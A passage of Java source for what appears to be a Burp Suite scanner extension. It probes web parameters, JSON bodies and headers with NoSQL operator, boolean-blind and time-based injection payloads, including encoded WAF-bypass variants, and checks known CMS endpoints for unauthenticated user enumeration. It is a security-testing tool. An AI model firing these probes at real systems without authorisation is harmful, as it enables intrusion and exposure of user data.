                // Step 3: Second 5s Sleep must again delay >= threshold!
                TimedResult step3Slow = sendTimedInsertionProbe(baseRR, insertionPoint, slowPayload);
                if (step3Slow != null && step3Slow.elapsedMs >= delayThresholdMs) {
                    IScanIssue iss = recordFinding(
                        baseRR, step3Slow.rr, step2Fast.rr,
                        "High", "Certain", engineType,
                        "YES VULNERABLE: 3-Step Verified " + label,
                        url, paramName, "3-Step Timing (5s -> 0s -> 5s)",
                        String.format("YES - 100%% VERIFIED (5s:%dms | 0s:%dms | 5s:%dms)",
                            step1Slow.elapsedMs, step2Fast.elapsedMs, step3Slow.elapsedMs),
                        String.format("Parameter '%s' passed 3-step mathematical timing verification for %s:\n"
                            + "- Baseline avg latency: %dms\n"
                            + "- Step 1 (5s Delay Payload): %dms\n"
                            + "- Step 2 (0s Control Payload): %dms\n"
                            + "- Step 3 (5s Re-Verification): %dms",
                            paramName, label, profile.avgLatencyMs, step1Slow.elapsedMs, step2Fast.elapsedMs, step3Slow.elapsedMs),
                        "Use parameterized queries and disable server-side JavaScript ($where) execution."
                    );
                    found.add(iss);
                    return found;
                }
            }
        }

        return found;
    }

    // =========================================================================
    // FULL REQUEST AUDITOR (URL/Form Bracket Operators + Nested JSON/GraphQL + Headers + CMS)
    // =========================================================================
    private List<IScanIssue> scanEntireRequest(IHttpRequestResponse baseRR, boolean includeParamInsertionPoints) {
        List<IScanIssue> found = new ArrayList<IScanIssue>();
        IRequestInfo reqInfo = helpers.analyzeRequest(baseRR);
        URL url = reqInfo.getUrl();
        BaselineProfile profile = calibrateBaseline(baseRR);
        if (profile == null) {
            return found;
        }

        // A. URL & Form Parameter Operator Bracket Injection ($eq vs $ne, $regex, Strapi/Directus/PayloadCMS/PostgREST)
        List<IParameter> params = reqInfo.getParameters();
        for (IParameter p : params) {
            byte pType = p.getType();
            if (pType != IParameter.PARAM_URL && pType != IParameter.PARAM_BODY) {
                continue;
            }
            String pName = p.getName();
            String pVal = p.getValue();
            if (pVal == null || pVal.isEmpty()) {
                pVal = "1";
            }

            // When triggered from right-click manual scan, also run the Insertion Point Auditor on every URL/Form parameter
            if (includeParamInsertionPoints) {
                IScannerInsertionPoint paramIP = new ParamInsertionPoint(helpers, baseRR.getRequest(), p);
                List<IScanIssue> paramIssues = auditInsertionPoint(baseRR, paramIP, url, pName, pVal, profile);
                if (!paramIssues.isEmpty()) {
                    found.addAll(paramIssues);
                }
            }

            List<String[]> bracketTests = new ArrayList<String[]>();
            if (chkRaw == null || chkRaw.isSelected()) {
                bracketTests.add(new String[]{
                    "MongoDB/CMS Bracket Operator [$eq] vs [$ne] (Raw)", "Raw",
                    pName + "[$eq]", pVal, pName + "[$ne]", pVal
                });
            }
            if (chkSingleEncoded == null || chkSingleEncoded.isSelected()) {
                bracketTests.add(new String[]{
                    "MongoDB/Strapi Operator %5B%24eq%5D vs %5B%24ne%5D (Single-Encoded)", "Single URL-Encoded",
                    pName + "%5B%24eq%5D", pVal, pName + "%5B%24ne%5D", pVal
                });
                bracketTests.add(new String[]{
                    "MongoDB Regex Mirror %5B%24regex%5D Match vs Impossible", "Single URL-Encoded",
                    pName + "%5B%24regex%5D", "^" + pVal + "$", pName + "%5B%24regex%5D", "^%5Cb$"
                });
                bracketTests.add(new String[]{
                    "Directus CMS Operator [_eq] vs [_neq]", "Single URL-Encoded",
                    pName + "%5B_eq%5D", pVal, pName + "%5B_neq%5D", pVal
                });
                bracketTests.add(new String[]{
                    "PayloadCMS Operator [equals] vs [not_equals]", "Single URL-Encoded",
                    pName + "%5Bequals%5D", pVal, pName + "%5Bnot_equals%5D", pVal
                });
                bracketTests.add(new String[]{
                    "PostgREST / Supabase Filter eq. vs neq.", "Single URL-Encoded",
                    pName, "eq." + pVal, pName, "neq." + pVal
                });
            }
            if (chkDoubleEncoded == null || chkDoubleEncoded.isSelected()) {
                bracketTests.add(new String[]{
                    "MongoDB/CMS Operator %255B%2524eq%255D vs %255B%2524ne%255D (Double-Encoded WAF Bypass)", "Double URL-Encoded",
                    pName + "%255B%2524eq%255D", pVal, pName + "%255B%2524ne%255D", pVal
                });
            }

            for (String[] bt : bracketTests) {
                String label = bt[0];
                String encMode = bt[1];
                String tKey = bt[2];
                String tVal = bt[3];
                String fKey = bt[4];
                String fVal = bt[5];

                IHttpRequestResponse trueRR = sendReplacedParam(baseRR, p, tKey, tVal);
                IHttpRequestResponse falseRR = sendReplacedParam(baseRR, p, fKey, fVal);
                if (trueRR == null || falseRR == null || trueRR.getResponse() == null || falseRR.getResponse() == null) {
                    continue;
                }

                ParsedResp tParsed = parseResp(trueRR.getResponse(), 0);
                ParsedResp fParsed = parseResp(falseRR.getResponse(), 0);

                String[] errHit = findNewError(profile.base.body, fParsed.body + "\n" + tParsed.body);
                if (errHit != null) {
                    IScanIssue iss = recordFinding(
                        baseRR, falseRR, trueRR,
                        "High", "Certain", errHit[0],
                        "YES VULNERABLE: Operator Error Injection on '" + pName + "' (" + errHit[0] + ")",
                        url, pName, encMode,
                        "YES - 100% CONFIRMED (Error: " + errHit[1] + ")",
                        "Replacing parameter '" + pName + "' with '" + fKey + "=" + fVal + "' triggered backend " + errHit[0] + " error '" + errHit[1] + "'.",
                        "Reject nested object/bracket query parameters in URL and form-urlencoded parsers."
                    );
                    found.add(iss);
                    break;
                }

                if (isCalibratedDifferentialMatch(profile, tParsed, fParsed)) {
                    IHttpRequestResponse verifyRR = sendReplacedParam(baseRR, p, tKey, tVal);
                    if (verifyRR != null && verifyRR.getResponse() != null) {
                        ParsedResp vtParsed = parseResp(verifyRR.getResponse(), 0);
                        if (isCalibratedDifferentialMatch(profile, vtParsed, fParsed)) {
                            IScanIssue iss = recordFinding(
                                baseRR, trueRR, falseRR,
                                "High", "Certain", "MongoDB / Headless CMS Filter",
                                "YES VULNERABLE: NoSQL/CMS Operator Injection [" + label + "]",
                                url, pName, encMode,
                                String.format("YES - 100%% VERIFIED (Base:%d/%dB == True:%d/%dB != False:%d/%dB)",
                                    profile.base.status, profile.base.length, tParsed.status, tParsed.length, fParsed.status, fParsed.length),
                                "The server parsed and executed the operator '" + tKey + "=" + tVal + "' (returning the calibrated baseline response), whereas the opposite operator '" + fKey + "=" + fVal + "' returned a distinct response.",
                                "Enforce strict primitive string/number type checking on all input parameters and strip '$' and bracket operators."
                            );
                            found.add(iss);
                            break;
                        }
                    }
                }
            }
        }

        // B. Recursive JSON & GraphQL Variables Body Auditor
        if (chkJsonObjects == null || chkJsonObjects.isSelected()) {
            found.addAll(auditJsonBody(baseRR, reqInfo, url, profile));
        }

        // C. HTTP Headers & Cookie Error/Time Auditor (X-Forwarded-For, User-Agent, Referer)
        if (chkHeadersAudit == null || chkHeadersAudit.isSelected()) {
            found.addAll(auditHeaders(baseRR, reqInfo, url, profile));
        }

        // D. Modern & Classic CMS Active Endpoint Auditing
        if (chkCmsChecks == null || chkCmsChecks.isSelected()) {
            found.addAll(auditCmsEndpoints(baseRR, url));
        }

        return found;
    }

    private static final Pattern JSON_SCALAR_FIELD = Pattern.compile("(\"([a-zA-Z0-9_\\-]+)\"\\s*:\\s*)(\"([^\"\\\\]*)\"|([0-9]+))");

    private List<IScanIssue> auditJsonBody(IHttpRequestResponse baseRR, IRequestInfo reqInfo, URL url, BaselineProfile profile) {
        List<IScanIssue> found = new ArrayList<IScanIssue>();
        byte[] rawReq = baseRR.getRequest();
        int bodyOffset = reqInfo.getBodyOffset();
        if (bodyOffset >= rawReq.length) {
            return found;
        }
        String bodyStr = helpers.bytesToString(Arrays.copyOfRange(rawReq, bodyOffset, rawReq.length)).trim();
        if (!bodyStr.startsWith("{") || !bodyStr.endsWith("}")) {
            return found;
        }

        List<String> headers = reqInfo.getHeaders();
        Matcher m = JSON_SCALAR_FIELD.matcher(bodyStr);
        while (m.find()) {
            String keyPrefix = m.group(1);
            String keyName = m.group(2);
            if ("query".equals(keyName) || "operationName".equals(keyName)) {
                continue;
            }
            String rawValueLiteral = m.group(3);
            String innerStringVal = m.group(4);
            int matchStart = m.start();
            int matchEnd = m.end();

            // 1. JSON Operator Object Pair: {"$eq": val} vs {"$ne": val}
            String trueJson = bodyStr.substring(0, matchStart) + keyPrefix + "{\"$eq\":" + rawValueLiteral + "}" + bodyStr.substring(matchEnd);
            String falseJson = bodyStr.substring(0, matchStart) + keyPrefix + "{\"$ne\":" + rawValueLiteral + "}" + bodyStr.substring(matchEnd);

            IHttpRequestResponse trueRR = sendRawBody(baseRR, headers, trueJson);
            IHttpRequestResponse falseRR = sendRawBody(baseRR, headers, falseJson);
            if (trueRR != null && falseRR != null && trueRR.getResponse() != null && falseRR.getResponse() != null) {
                ParsedResp tParsed = parseResp(trueRR.getResponse(), 0);
                ParsedResp fParsed = parseResp(falseRR.getResponse(), 0);

                String[] errHit = findNewError(profile.base.body, fParsed.body + "\n" + tParsed.body);
                if (errHit != null) {
                    found.add(recordFinding(
                        baseRR, falseRR, trueRR,
                        "High", "Certain", errHit[0],
                        "YES VULNERABLE: JSON Operator Error Injection on '" + keyName + "' (" + errHit[0] + ")",
                        url, "JSON:" + keyName, "JSON Object",
                        "YES - 100% CONFIRMED (Error: " + errHit[1] + ")",
                        "Injecting JSON operator object into key '" + keyName + "' triggered backend " + errHit[0] + " error '" + errHit[1] + "'.",
                        "Validate that JSON fields are primitive scalars before passing to database queries."
                    ));
                    continue;
                }

                if (isCalibratedDifferentialMatch(profile, tParsed, fParsed)) {
                    found.add(recordFinding(
                        baseRR, trueRR, falseRR,
                        "High", "Certain", "MongoDB / JSON NoSQL",
                        "YES VULNERABLE: JSON Object Operator NoSQL Injection on '" + keyName + "'",
                        url, "JSON:" + keyName, "JSON Object ($eq vs $ne)",
                        String.format("YES - 100%% VERIFIED (Base:%d/%dB == $eq:%d/%dB != $ne:%d/%dB)",
                            profile.base.status, profile.base.length, tParsed.status, tParsed.length, fParsed.status, fParsed.length),
                        "JSON key '" + keyName + "' accepted a nested MongoDB operator object {\"$eq\": " + rawValueLiteral + "} and returned the calibrated baseline response, while {\"$ne\": " + rawValueLiteral + "} returned a distinct response.",
                        "Enforce strict JSON schema validation (reject nested objects where scalars are expected)."
                    ));
                    continue;
                }
            }

            // 2. If scalar string in JSON/GraphQL variables, also test SQL/NoSQL string boolean differential inside the JSON string!
            if (innerStringVal != null) {
                String sqlTrueJson = bodyStr.substring(0, matchStart) + keyPrefix + "\"" + innerStringVal + "' AND '1'='1\"" + bodyStr.substring(matchEnd);
                String sqlFalseJson = bodyStr.substring(0, matchStart) + keyPrefix + "\"" + innerStringVal + "' AND '1'='2\"" + bodyStr.substring(matchEnd);
                IHttpRequestResponse stRR = sendRawBody(baseRR, headers, sqlTrueJson);
                IHttpRequestResponse sfRR = sendRawBody(baseRR, headers, sqlFalseJson);
                if (stRR != null && sfRR != null && stRR.getResponse() != null && sfRR.getResponse() != null) {
                    ParsedResp stParsed = parseResp(stRR.getResponse(), 0);
                    ParsedResp sfParsed = parseResp(sfRR.getResponse(), 0);
                    String[] errHit2 = findNewError(profile.base.body, sfParsed.body + "\n" + stParsed.body);
                    if (errHit2 != null) {
                        found.add(recordFinding(
                            baseRR, sfRR, stRR,
                            "High", "Certain", errHit2[0],
                            "YES VULNERABLE: JSON Field Error-Based SQL/NoSQLi on '" + keyName + "' (" + errHit2[0] + ")",
                            url, "JSON:" + keyName, "JSON String SQLi/NoSQLi",
                            "YES - 100% CONFIRMED (Error: " + errHit2[1] + ")",
                            "Injecting SQL/NoSQL quote payload into JSON key '" + keyName + "' triggered backend " + errHit2[0] + " error '" + errHit2[1] + "'.",
                            "Use parameterized queries for all JSON body and GraphQL variable fields."
                        ));
                    } else if (isCalibratedDifferentialMatch(profile, stParsed, sfParsed)) {
                        found.add(recordFinding(
                            baseRR, stRR, sfRR,
                            "High", "Certain", "SQL / NoSQL JSON Engine",
                            "YES VULNERABLE: JSON Field Boolean Blind Injection on '" + keyName + "'",
                            url, "JSON:" + keyName, "JSON String ('1'='1 vs '1'='2)",
                            String.format("YES - 100%% VERIFIED (Base:%d/%dB == True:%d/%dB != False:%d/%dB)",
                                profile.base.status, profile.base.length, stParsed.status, stParsed.length, sfParsed.status, sfParsed.length),
                            "JSON key '" + keyName + "' evaluated boolean condition '1'='1 identically to the baseline, while '1'='2 returned a distinct response.",
                            "Use parameterized queries for all JSON fields."
                        ));
                    }
                }
            }
        }

        return found;
    }

    private List<IScanIssue> auditHeaders(IHttpRequestResponse baseRR, IRequestInfo reqInfo, URL url, BaselineProfile profile) {
        List<IScanIssue> found = new ArrayList<IScanIssue>();
        byte[] rawReq = baseRR.getRequest();
        int bodyOffset = reqInfo.getBodyOffset();
        byte[] bodyBytes = bodyOffset < rawReq.length ? Arrays.copyOfRange(rawReq, bodyOffset, rawReq.length) : new byte[0];

        String[] targetHeaders = new String[]{"X-Forwarded-For", "User-Agent", "Referer"};
        for (String hName : targetHeaders) {
            List<String> mutatedHeaders = new ArrayList<String>();
            boolean replaced = false;
            for (String h : reqInfo.getHeaders()) {
                if (h.toLowerCase().startsWith(hName.toLowerCase() + ":")) {
                    mutatedHeaders.add(h + "'\"`\\;$zr7");
                    replaced = true;
                } else {
                    mutatedHeaders.add(h);
                }
            }
            if (!replaced) {
                mutatedHeaders.add(hName + ": 127.0.0.1'\"`\\;$zr7");
            }

            byte[] msg = helpers.buildHttpMessage(mutatedHeaders, bodyBytes);
            probesSent++;
            IHttpRequestResponse hRR = callbacks.makeHttpRequest(baseRR.getHttpService(), msg);
            if (hRR != null && hRR.getResponse() != null) {
                ParsedResp hp = parseResp(hRR.getResponse(), 0);
                String[] errHit = findNewError(profile.base.body, hp.body);
                if (errHit != null) {
                    found.add(recordFinding(
                        baseRR, hRR, null,
                        "High", "Certain", errHit[0],
                        "YES VULNERABLE: HTTP Header Injection on '" + hName + "' (" + errHit[0] + ")",
                        url, "Header:" + hName, "HTTP Header Probe",
                        "YES - 100% CONFIRMED (Error: " + errHit[1] + ")",
                        "Injecting syntax probe into HTTP header '" + hName + "' triggered backend " + errHit[0] + " error '" + errHit[1] + "'.",
                        "Parameterize all database logging and analytics queries that read HTTP headers."
                    ));
                }
            }
        }

        return found;
    }

    private List<IScanIssue> auditCmsEndpoints(IHttpRequestResponse baseRR, URL url) {
        List<IScanIssue> found = new ArrayList<IScanIssue>();
        String hostKey = url.getProtocol() + "://" + url.getHost() + ":" + url.getPort();
        if (!activeCmsHosts.add(hostKey)) {
            return found;
        }
        IHttpService service = baseRR.getHttpService();

        String[][] cmsProbes = new String[][]{
            {"Strapi Headless CMS", "/api/users", "\"username\"", "\"email\"", "High", "Strapi CMS Unauthenticated User Enumeration (/api/users)"},
            {"Strapi Headless CMS", "/admin/init", "\"hasAdmin\"", "\"uuid\"", "Information", "Strapi CMS Admin Init Metadata Exposed (/admin/init)"},
            {"Directus Headless CMS", "/users", "\"data\"", "\"email\"", "High", "Directus CMS Unauthenticated User Directory Exposed (/users)"},
            {"Directus Headless CMS", "/server/info", "\"project\"", "\"directus\"", "Low", "Directus CMS Server Configuration Exposed (/server/info)"},
            {"PayloadCMS", "/api/access", "\"collections\"", "\"canAccessAdmin\"", "Low", "PayloadCMS Access Control Matrix Exposed (/api/access)"},
            {"WordPress REST API", "/wp-json/wp/v2/users", "\"slug\"", "\"avatar_urls\"", "Medium", "WordPress REST API User Enumeration (/wp-json/wp/v2/users)"},
            {"WordPress REST Route", "/?rest_route=/wp/v2/users", "\"slug\"", "\"name\"", "Medium", "WordPress REST Route Bypass User Enumeration (/?rest_route=/wp/v2/users)"},
            {"Drupal JSON:API", "/jsonapi/user/user", "\"drupal_internal__uid\"", "\"display_name\"", "Medium", "Drupal JSON:API User Collection Exposed (/jsonapi/user/user)"},
            {"Joomla v4/v5 API", "/api/index.php/v1/users", "\"attributes\"", "\"username\"", "High", "Joomla REST API User Enumeration (/api/index.php/v1/users)"},
            {"Ghost CMS", "/ghost/api/admin/site/", "\"site\"", "\"version\"", "Information", "Ghost CMS Admin Site Metadata Exposed (/ghost/api/admin/site/)"},
            {"CouchDB", "/_all_dbs", "\"_users\"", "[", "High", "CouchDB System Databases Exposed (/_all_dbs)"}
        };

        for (String[] probe : cmsProbes) {
            String cmsName = probe[0];
            String path = probe[1];
            String marker1 = probe[2];
            String marker2 = probe[3];
            String severity = probe[4];
            String title = probe[5];

            try {
                URL targetUrl = new URL(url.getProtocol(), url.getHost(), url.getPort(), path);
                byte[] reqBytes = helpers.buildHttpRequest(targetUrl);
                probesSent++;
                IHttpRequestResponse probeRR = callbacks.makeHttpRequest(service, reqBytes);
                if (probeRR == null || probeRR.getResponse() == null) {
                    continue;
                }
                ParsedResp pResp = parseResp(probeRR.getResponse(), 0);
                if (pResp.status == 200 && pResp.body.contains(marker1) && pResp.body.contains(marker2)) {
                    IScanIssue iss = recordFinding(
                        baseRR, probeRR, null,
                        severity, "Certain", cmsName,
                        "YES VULNERABLE: " + title,
                        targetUrl, path, "CMS Endpoint Audit",
                        "YES - 100% CONFIRMED (HTTP 200 | Matched " + marker1 + ")",
                        "The " + cmsName + " endpoint '" + path + "' is publicly accessible without authentication.",
                        "Restrict public read permissions on " + cmsName + " user and system endpoints."
                    );
                    found.add(iss);
                }
            } catch (Exception ignored) {
            }
        }

        return found;
    }

    private IHttpRequestResponse sendInsertionProbe(IHttpRequestResponse baseRR, IScannerInsertionPoint insertionPoint, String payloadStr) {
        try {
            byte[] reqBytes = insertionPoint.buildRequest(helpers.stringToBytes(payloadStr));
            probesSent++;
            return callbacks.makeHttpRequest(baseRR.getHttpService(), reqBytes);
        } catch (Exception e) {
            return null;
        }
    }

    private TimedResult sendTimedInsertionProbe(IHttpRequestResponse baseRR, IScannerInsertionPoint insertionPoint, String payloadStr) {
        try {
            byte[] reqBytes = insertionPoint.buildRequest(helpers.stringToBytes(payloadStr));
            probesSent++;
            long t0 = System.currentTimeMillis();
            IHttpRequestResponse rr = callbacks.makeHttpRequest(baseRR.getHttpService(), reqBytes);
            long elapsed = System.currentTimeMillis() - t0;
            if (rr == null || rr.getResponse() == null) {
                return null;
            }
            return new TimedResult(rr, elapsed);
        } catch (Exception e) {
            return null;
        }
    }

    private IHttpRequestResponse sendReplacedParam(IHttpRequestResponse baseRR, IParameter oldParam, String newName, String newVal) {
        try {
            byte[] rawReq = baseRR.getRequest();
            int nameStart = oldParam.getNameStart();
            int valEnd = oldParam.getValueEnd();
            String prefix = helpers.bytesToString(Arrays.copyOfRange(rawReq, 0, nameStart));
            String suffix = helpers.bytesToString(Arrays.copyOfRange(rawReq, valEnd, rawReq.length));
            byte[] mutatedBytes = helpers.stringToBytes(prefix + newName + "=" + newVal + suffix);
            IRequestInfo info = helpers.analyzeRequest(mutatedBytes);
            int bodyOffset = info.getBodyOffset();
            byte[] bodyBytes = bodyOffset < mutatedBytes.length ? Arrays.copyOfRange(mutatedBytes, bodyOffset, mutatedBytes.length) : new byte[0];
            byte[] rebuilt = helpers.buildHttpMessage(info.getHeaders(), bodyBytes);
            probesSent++;
            return callbacks.makeHttpRequest(baseRR.getHttpService(), rebuilt);
        } catch (Exception e) {
            return null;
        }
    }

    private IHttpRequestResponse sendRawBody(IHttpRequestResponse baseRR, List<String> headers, String newBodyStr) {
        try {
            byte[] reqBytes = helpers.buildHttpMessage(headers, helpers.stringToBytes(newBodyStr));
            probesSent++;
            return callbacks.makeHttpRequest(baseRR.getHttpService(), reqBytes);
        } catch (Exception e) {
            return null;
        }
    }

    private ParsedResp parseResp(byte[] respBytes, long latencyMs) {
        IResponseInfo info = helpers.analyzeResponse(respBytes);
        int status = info.getStatusCode();
        int offset = info.getBodyOffset();
        String body = helpers.bytesToString(Arrays.copyOfRange(respBytes, offset, respBytes.length));
        return new ParsedResp(status, body, body.length());
    }

    private String[] findNewError(String baseBody, String testBody) {
        for (Map.Entry<String, String[]> entry : ERROR_SIGNATURES.entrySet()) {
            String engine = entry.getKey();
            for (String sig : entry.getValue()) {
                if (testBody.contains(sig) && !baseBody.contains(sig)) {
                    return new String[]{engine, sig};
                }
            }
        }
        return null;
    }

    // Calibrated differential comparison using sqlmap-style dynamic token masking
    private boolean isCalibratedDifferentialMatch(BaselineProfile profile, ParsedResp tResp, ParsedResp fResp) {
        ParsedResp base = profile.base;
        if (base.status >= 500 || base.length == 0) {
            return false;
        }
        if (tResp.status != base.status) {
            return false;
        }
        if (fResp.status != base.status && calibratedSimilarity(base.body, tResp.body, profile.dynamicTokens) >= 0.88) {
            return true;
        }
        double simTrue = calibratedSimilarity(base.body, tResp.body, profile.dynamicTokens);
        double simFalse = calibratedSimilarity(base.body, fResp.body, profile.dynamicTokens);
        int lenDiff = Math.abs(tResp.length - fResp.length);
        return simTrue >= 0.92 && simFalse <= 0.76 && lenDiff >= 20;
    }

    private double calibratedSimilarity(String a, String b, Set<String> dynamicMask) {
        if (a.equals(b)) {
            return 1.0;
        }
        int la = a.length();
        int lb = b.length();
        if (la == 0 || lb == 0) {
            return 0.0;
        }
        String[] wa = a.substring(0, Math.min(la, 5000)).split("\\s+");
        String[] wb = b.substring(0, Math.min(lb, 5000)).split("\\s+");
        Set<String> setA = new HashSet<String>();
        Set<String> setB = new HashSet<String>();
        for (String w : wa) {
            if (!dynamicMask.contains(w)) {
                setA.add(w);
            }
        }
        for (String w : wb) {
            if (!dynamicMask.contains(w)) {
                setB.add(w);
            }
        }
        if (setA.isEmpty() && setB.isEmpty()) {
            return 1.0;
        }
        if (setA.isEmpty() || setB.isEmpty()) {
            return 0.0;
        }
        int common = 0;
        for (String w : setA) {
            if (setB.contains(w)) {
                common++;
            }
        }
        return (double) common / (double) Math.max(setA.size(), setB.size());
    }

    private IScanIssue recordFinding(
            IHttpRequestResponse baseRR,
            IHttpRequestResponse trueRR,
            IHttpRequestResponse falseRR,
            String severity,
            String confidence,
            String engine,
            String title,
            URL url,
            String param,
            String encoding,
            String verdict,
            String detail,
            String remediation) {

        if ("High".equals(severity)) {
            confirmedHigh++;
        }

        final int rowIdx;
        synchronized (findings) {
            FindingEntry entry = new FindingEntry(
                findings.size() + 1,
                new SimpleDateFormat("HH:mm:ss").format(new Date()),
                verdict, severity, confidence, engine, title, url, param, encoding, baseRR, trueRR, falseRR
            );
            findings.add(entry);
            rowIdx = findings.size() - 1;
        }

        if (tableModel != null) {
            SwingUtilities.invokeLater(new Runnable() {
                @Override
                public void run() {
                    tableModel.fireTableRowsInserted(rowIdx, rowIdx);
                }
            });
        }

        callbacks.printOutput("[!] " + verdict + " | " + title + " | URL: " + url + " | Param: " + param);

        IHttpRequestResponse[] msgs = falseRR == null
            ? new IHttpRequestResponse[]{baseRR, trueRR}
            : new IHttpRequestResponse[]{baseRR, trueRR, falseRR};

        return new CustomScanIssue(trueRR.getHttpService(), url, msgs, title, detail, remediation, severity, confidence);
    }

    private static class ParamInsertionPoint implements IScannerInsertionPoint {
        private final IExtensionHelpers helpers;
        private final byte[] baseReq;
        private final IParameter param;

        ParamInsertionPoint(IExtensionHelpers helpers, byte[] baseReq, IParameter param) {
            this.helpers = helpers;
            this.baseReq = baseReq;
            this.param = param;
        }

        @Override public String getInsertionPointName() { return param.getName(); }
        @Override public String getBaseValue() { return param.getValue(); }
        @Override public byte getInsertionPointType() { return param.getType(); }
        @Override public int[] getPayloadOffsets(byte[] payload) {
            return new int[]{param.getValueStart(), param.getValueStart() + payload.length};
        }
        @Override
        public byte[] buildRequest(byte[] payload) {
            int valStart = param.getValueStart();
            int valEnd = param.getValueEnd();
            byte[] out = new byte[valStart + payload.length + (baseReq.length - valEnd)];
            System.arraycopy(baseReq, 0, out, 0, valStart);
            System.arraycopy(payload, 0, out, valStart, payload.length);
            System.arraycopy(baseReq, valEnd, out, valStart + payload.length, baseReq.length - valEnd);
            IRequestInfo info = helpers.analyzeRequest(out);
            int bodyOffset = info.getBodyOffset();
            byte[] bodyBytes = bodyOffset < out.length ? Arrays.copyOfRange(out, bodyOffset, out.length) : new byte[0];
            return helpers.buildHttpMessage(info.getHeaders(), bodyBytes);
        }
    }

    private static class BaselineProfile {
        final ParsedResp base;
        final Set<String> dynamicTokens;
        final long avgLatencyMs;

        BaselineProfile(ParsedResp base, Set<String> dynamicTokens, long avgLatencyMs) {
            this.base = base;
            this.dynamicTokens = dynamicTokens;
            this.avgLatencyMs = avgLatencyMs;
        }
    }

    private static class TimedResult {
        final IHttpRequestResponse rr;
        final long elapsedMs;

        TimedResult(IHttpRequestResponse rr, long elapsedMs) {
            this.rr = rr;
            this.elapsedMs = elapsedMs;
        }
    }

    private static class ParsedResp {
        final int status;
        final String body;
        final int length;

        ParsedResp(int status, String body, int length) {
            this.status = status;
            this.body = body;
            this.length = length;
        }
    }

    private static class FindingEntry {
        final int idx;
        final String timestamp;
        final String verdict;
        final String severity;
        final String confidence;
        final String engine;
        final String title;
        final URL url;
        final String param;
        final String encoding;
        final IHttpRequestResponse baseRR;
        final IHttpRequestResponse trueRR;
        final IHttpRequestResponse falseRR;

        FindingEntry(int idx, String timestamp, String verdict, String severity, String confidence,
                     String engine, String title, URL url, String param, String encoding,
                     IHttpRequestResponse baseRR, IHttpRequestResponse trueRR, IHttpRequestResponse falseRR) {
            this.idx = idx;
            this.timestamp = timestamp;
            this.verdict = verdict;
            this.severity = severity;
            this.confidence = confidence;
            this.engine = engine;
            this.title = title;
            this.url = url;
            this.param = param;
            this.encoding = encoding;
            this.baseRR = baseRR;
            this.trueRR = trueRR;
            this.falseRR = falseRR;
        }
    }

    private class FindingsTableModel extends AbstractTableModel {
        private static final long serialVersionUID = 1L;
        private final String[] COLUMNS = new String[]{
            "#", "Time", "Verdict", "Severity", "Confidence", "Engine / DB / CMS", "Vulnerability", "URL", "Parameter", "Encoding / Method"
        };

        @Override
        public int getRowCount() {
            synchronized (findings) {
                return findings.size();
            }
        }

        @Override
        public int getColumnCount() {
            return COLUMNS.length;
        }

        @Override
        public String getColumnName(int col) {
            return COLUMNS[col];
        }

        @Override
        public Object getValueAt(int row, int col) {
            FindingEntry f;
            synchronized (findings) {
                f = findings.get(row);
            }
            switch (col) {
                case 0: return String.valueOf(f.idx);
                case 1: return f.timestamp;
                case 2: return f.verdict;
                case 3: return f.severity;
                case 4: return f.confidence;
                case 5: return f.engine;
                case 6: return f.title;
                case 7: return f.url.toString();
                case 8: return f.param;
                case 9: return f.encoding;
                default: return "";
            }
        }
    }

    private static class CustomScanIssue implements IScanIssue {
        private final IHttpService httpService;
        private final URL url;
        private final IHttpRequestResponse[] httpMessages;
        private final String name;
        private final String detail;
        private final String remediation;
        private final String severity;
        private final String confidence;

        CustomScanIssue(IHttpService httpService, URL url, IHttpRequestResponse[] httpMessages,
                        String name, String detail, String remediation, String severity, String confidence) {
            this.httpService = httpService;
            this.url = url;
            this.httpMessages = httpMessages;
            this.name = name;
            this.detail = detail;
            this.remediation = remediation;
            this.severity = severity;
            this.confidence = confidence;
        }

        @Override public URL getUrl() { return url; }
        @Override public String getIssueName() { return "[ZR7 v3.0] " + name; }
        @Override public int getIssueType() { return 0x08000000; }
        @Override public String getSeverity() { return severity; }
        @Override public String getConfidence() { return confidence; }
        @Override public String getIssueBackground() {
            return "SQL Injection, NoSQL Injection, and Headless CMS Filter Injection occur when user-supplied parameters "
                 + "(in URL query strings, POST bodies, JSON/GraphQL payloads, or HTTP headers) are evaluated directly by "
                 + "relational databases (MySQL, PostgreSQL, MSSQL, Oracle, SQLite) or document/CMS engines (MongoDB, CouchDB, "
                 + "Elasticsearch, Redis, DynamoDB, Strapi, Directus, PayloadCMS, Drupal JSON:API, WordPress).";
        }
        @Override public String getRemediationBackground() { return remediation; }
        @Override public String getIssueDetail() { return detail; }
        @Override public String getRemediationDetail() { return remediation; }
        @Override public IHttpRequestResponse[] getHttpMessages() { return httpMessages; }
        @Override public IHttpService getHttpService() { return httpService; }
    }
}
